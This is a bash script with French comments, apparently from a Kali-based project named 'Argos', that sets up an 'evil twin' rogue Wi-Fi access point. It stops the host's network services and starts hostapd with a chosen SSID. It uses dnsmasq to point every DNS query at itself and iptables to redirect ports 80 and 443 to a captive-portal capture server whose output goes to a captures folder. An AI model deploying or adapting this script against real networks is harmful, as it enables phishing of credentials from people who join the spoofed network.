#!/bin/bash

# Arguments
SSID="${1:-Test-Evil-Twin}"
CHANNEL="${2:-6}"
TEMPLATE_FILE="${3:-}"

echo "=== Démarrage Evil Twin Argos ==="
echo "SSID: $SSID"
echo "Canal: $CHANNEL"
echo "Template: $TEMPLATE_FILE"

# Arrêter tous les processus existants
echo "Arrêt des processus existants..."
sudo pkill -9 hostapd 2>/dev/null
sudo pkill -9 dnsmasq 2>/dev/null
sudo pkill -f "capture_server.py" 2>/dev/null
sudo systemctl stop NetworkManager 2>/dev/null
sudo pkill -9 wpa_supplicant 2>/dev/null
sleep 2

# Configurer wlan1
echo "Configuration de wlan1..."
sudo ip link set wlan1 down
sudo ip addr flush dev wlan1
sudo ip link set wlan1 up
sudo iw dev wlan1 set type __ap 2>/dev/null || true
sudo ip addr add 192.168.100.1/24 dev wlan1

# Créer config hostapd
echo "Création config hostapd..."
sudo tee /tmp/hostapd_evil.conf > /dev/null <<EOF
interface=wlan1
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CHANNEL
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
EOF

# Créer config dnsmasq
echo "Création config dnsmasq..."
sudo tee /tmp/dnsmasq_evil.conf > /dev/null <<EOF
interface=wlan1
bind-interfaces
listen-address=192.168.100.1
dhcp-range=192.168.100.10,192.168.100.250,12h
dhcp-option=3,192.168.100.1
dhcp-option=6,192.168.100.1
address=/#/192.168.100.1
log-dhcp
log-queries
EOF

# Configurer iptables pour rediriger vers le portail
echo "Configuration iptables..."
sudo iptables -t nat -F PREROUTING 2>/dev/null
sudo iptables -t nat -A PREROUTING -i wlan1 -p tcp --dport 80 -j DNAT --to-destination 192.168.100.1:80
sudo iptables -t nat -A PREROUTING -i wlan1 -p tcp --dport 443 -j DNAT --to-destination 192.168.100.1:80
sudo iptables -t nat -A PREROUTING -i wlan1 -p udp --dport 53 -j DNAT --to-destination 192.168.100.1:53

# Activer le forwarding
sudo sysctl -w net.ipv4.ip_forward=1 > /dev/null

# Démarrer dnsmasq
echo "Démarrage dnsmasq..."
sudo dnsmasq -C /tmp/dnsmasq_evil.conf -x /tmp/dnsmasq_evil.pid

# Démarrer hostapd
echo "Démarrage hostapd..."
sudo hostapd /tmp/hostapd_evil.conf -B -P /tmp/hostapd_evil.pid

# Attendre que l'interface soit prête
sleep 2

# Démarrer le serveur de capture
echo "Démarrage du serveur de capture..."
if [ -n "$TEMPLATE_FILE" ] && [ -f "$TEMPLATE_FILE" ]; then
    echo "Utilisation du template: $TEMPLATE_FILE"
    export TEMPLATE_FILE="$TEMPLATE_FILE"
fi

cd /home/kali/argos
sudo touch /home/kali/argos/logs/server.log
sudo chown kali:kali /home/kali/argos/logs/server.log
sudo -E python3 capture_server.py > /home/kali/argos/logs/server.log 2>&1 &
echo $! > /tmp/capture_server.pid

echo ""
echo "=== Evil Twin '$SSID' démarré avec succès ==="
echo "Interface: wlan1"
echo "IP: 192.168.100.1"
echo "Canal: $CHANNEL"
if [ -n "$TEMPLATE_FILE" ]; then
    echo "Template: $TEMPLATE_FILE"
fi
echo "Captures: /home/kali/argos/captures/"
echo "Logs: /home/kali/argos/logs/server.log"
echo ""
echo "Pour arrêter: /home/kali/argos/stop_evil_twin.sh"